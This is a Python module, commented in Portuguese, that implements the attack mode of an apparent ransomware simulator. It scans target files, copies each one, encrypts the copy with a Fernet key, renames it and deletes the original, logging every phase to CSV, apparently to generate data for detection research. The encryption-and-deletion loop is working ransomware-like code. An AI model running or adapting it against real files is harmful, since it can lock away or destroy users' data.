"""Modo --atacar: as cinco fases do ataque simulado.

1. varredura     lista os arquivos-alvo
2. cópia         copia o original para .tmp
3. criptografia  cifra a cópia
4. renomeação    .tmp vira .cifrado
5. exclusão      apaga o original
"""

import shutil
import sys
import time
from datetime import datetime

from config import EXTENSAO_CIFRADO, EXTENSAO_TEMPORARIA, PASTA_DADOS, PAUSA_POR_PERFIL
from cripto import carregar_ou_criar_chave, cifrar
from registro import LogSimulador
from seguranca import percorrer_arquivos


def listar_arquivos_alvo(alvo):
    """Arquivos que ainda não foram cifrados."""
    return [caminho for caminho in percorrer_arquivos(alvo)
            if caminho.suffix not in (EXTENSAO_CIFRADO, EXTENSAO_TEMPORARIA)]


def atacar(alvo, perfil):
    fernet = carregar_ou_criar_chave()
    pausa = PAUSA_POR_PERFIL[perfil]

    PASTA_DADOS.mkdir(exist_ok=True)
    carimbo = datetime.now().strftime("%Y%m%d_%H%M%S")
    log = LogSimulador(PASTA_DADOS / f"simulador_{carimbo}_{perfil}.csv")

    inicio = time.monotonic()

    # Fase 1: varredura (descobre o que vai ser atacado)
    log.registrar("inicio", alvo, "inicio")
    arquivos = listar_arquivos_alvo(alvo)
    for caminho in arquivos:
        log.registrar("listar", caminho, "varredura")

    if not arquivos:
        log.fechar()
        sys.exit(f"Nenhum arquivo para atacar em {alvo}. Rode antes com --preparar.")

    # Fases 2 a 5, arquivo por arquivo, como um ransomware real faria
    for caminho in arquivos:
        copia = caminho.with_name(caminho.name + EXTENSAO_TEMPORARIA)
        destino = caminho.with_name(caminho.name + EXTENSAO_CIFRADO)

        shutil.copyfile(caminho, copia)                               # fase 2
        log.registrar("copiar", copia, "copia")

        copia.write_bytes(cifrar(fernet, copia.read_bytes()))         # fase 3
        log.registrar("criptografar", copia, "criptografia")

        copia.rename(destino)                                         # fase 4
        log.registrar("renomear", destino, "renomeacao")

        caminho.unlink()                                              # fase 5
        log.registrar("excluir", caminho, "exclusao")

        if pausa:
            time.sleep(pausa)

    log.registrar("fim", alvo, "fim")
    log.fechar()

    duracao = time.monotonic() - inicio
    print(f"Perfil: {perfil}")
    print(f"Arquivos cifrados: {len(arquivos)}")
    print(f"Tempo de execução: {duracao:.2f} s")
    print(f"Log: {log.caminho}")
